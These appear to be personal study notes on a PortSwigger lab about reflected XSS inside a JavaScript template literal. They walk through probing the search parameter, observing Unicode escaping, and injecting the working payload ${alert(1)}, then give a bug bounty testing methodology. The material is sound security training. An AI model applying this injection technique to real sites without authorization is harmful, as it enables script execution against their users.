## Lab Information

- **Category:** Cross-Site Scripting (XSS)
    
- **Type:** Reflected XSS
    
- **Context:** JavaScript Template Literal
    
- **Difficulty:** Apprentice
    

---

## Objective

Exploit a reflected XSS vulnerability in the blog search functionality by executing JavaScript inside a JavaScript template literal.

---

## Vulnerability

The `search` parameter is reflected inside a JavaScript template literal:

```javascript
var message = `0 search results for 'USER_INPUT'`;
```

The application applies Unicode escaping to several characters, including:

```text
<
>
'
"
\
`
```

This prevents many traditional XSS payloads from working.

However, the input is still placed inside a JavaScript **template literal**, which supports embedded JavaScript expressions using:

```javascript
${...}
```

---

# Testing Process

## 1. Identify the Reflection

Start with a harmless value:

```text
search=aaaa
```

The response contains:

```javascript
var message = `0 search results for 'aaaa'`;
```

This confirms that the `search` parameter is reflected inside a template literal.

---

## 2. Identify the Context

The important source code is:

```javascript
var message = `0 search results for 'USER_INPUT'`;
```

Therefore:

```text
JavaScript
    ↓
Template Literal
    ↓
` ... `
```

This is different from a normal JavaScript string.

---

## 3. Analyze Character Encoding

Testing a single quote:

```text
'testxxs
```

produced:

```javascript
var message = `0 search results for '\u0027testxxs'`;
```

The application converted:

```text
'
```

into:

```text
\u0027
```

This indicates Unicode escaping.

The lab also protects:

```text
<
>
'
"
\
`
```

Therefore, traditional payloads such as:

```html
<script>alert(1)</script>
```

are not suitable.

---

# 4. Understand Template Literals

JavaScript template literals support embedded expressions:

```javascript
`${expression}`
```

The expression inside `${...}` is evaluated as JavaScript.

For example:

```javascript
`${alert(1)}`
```

causes:

```javascript
alert(1)
```

to execute.

This provides an alternative to breaking out of the template literal.

---

# 5. Test Template Expression Injection

The payload used was:

```javascript
${alert(1)}$
```

The response became conceptually:

```javascript
var message = `0 search results for '${alert(1)}'`;
```

The browser evaluates:

```javascript
${alert(1)}
```

as a JavaScript expression.

The `alert()` function therefore executes.

---

# Why the Attack Works

The important point is that the payload never needs to escape:

```javascript
`
```

The input remains inside the original template literal:

```javascript
var message = `0 search results for '${alert(1)}'`;
```

But `${...}` has special meaning inside template literals.

The JavaScript engine interprets:

```javascript
${alert(1)}
```

as an expression and executes it.

Therefore:

```text
Break out of template literal
        ❌ Not required

Inject template expression
        ✅
```

---

# Payload Breakdown

```javascript
${...}
```

Creates an embedded JavaScript expression inside the template literal.

---

```javascript
alert(1)
```

Executes JavaScript and confirms successful XSS.

---

```text
$
```

The additional trailing character is not required for the core JavaScript execution; the important part is the `${...}` expression.

---

# Why Traditional Payloads Fail

A payload such as:

```html
<script>alert(1)</script>
```

depends on HTML interpretation.

However, the application Unicode-escapes angle brackets:

```text
< → Unicode escape
> → Unicode escape
```

Therefore the browser does not interpret the payload as an HTML script element.

Similarly, attempting to directly use:

```javascript
`
```

is ineffective because the backtick is escaped.

---

# Context Analysis

The correct reasoning process was:

```text
Reflection
    ↓
JavaScript
    ↓
Template Literal
    ↓
Special characters are Unicode-escaped
    ↓
Direct breakout ❌
    ↓
Understand Template Literal syntax
    ↓
${...} expression
    ↓
JavaScript execution
```

---

# Bug Bounty Methodology

When a parameter is reflected inside a template literal:

## 1. Identify the Context

Look for:

```javascript
var x = `INPUT`;
```

---

## 2. Map Character Handling

Test:

```text
<
>
'
"
\
`
$
{
}
```

Determine whether they are:

- Unicode-escaped
    
- Backslash-escaped
    
- HTML-encoded
    
- Removed
    
- Reflected unchanged
    

---

## 3. Don't Assume You Need a Breakout

For a normal JavaScript string:

```javascript
var x = 'INPUT';
```

you usually investigate quote breakout.

For a template literal:

```javascript
var x = `INPUT`;
```

also investigate:

```javascript
${...}
```

because template literals support embedded expressions.

---

## 4. Confirm JavaScript Execution

For a PortSwigger lab,:

```javascript
alert(1)
```

is enough to confirm successful execution.

In a real assessment, use a harmless proof-of-concept appropriate to the target and authorization.

---

# Testing Checklist

-  Identify reflected parameter
    
-  Confirm reflection
    
-  Identify template literal context
    
-  Test special-character encoding
    
-  Identify Unicode escaping
    
-  Confirm backticks are protected
    
-  Understand `${...}` syntax
    
-  Test expression injection
    
-  Execute JavaScript
    
-  Confirm XSS
    

---

# Key Takeaways

- Template literals are a distinct JavaScript XSS context.
    
- You don't always need to escape the surrounding backticks.
    
- `${...}` allows JavaScript expressions inside template literals.
    
- Unicode escaping of `<`, `>`, quotes, and backticks does not necessarily prevent XSS.
    
- Context analysis is more important than blindly trying common XSS payloads.
    
- When a delimiter is protected, look for **syntax native to the current context**.
    

---

# Related Notes

- [[03-Reflected-XSS]]
    
- [[06-XSS-Context-Analysis]]
    
- [[09-JavaScript-Context-XSS]]
    
- [[10-Template-Literal-XSS]]
    
- [[12-XSS-Filter-Bypass]]
    
- [[17-XSS-Payload-CheatSheet]]
    
- [[18-XSS-Bug-Bounty-Methodology]]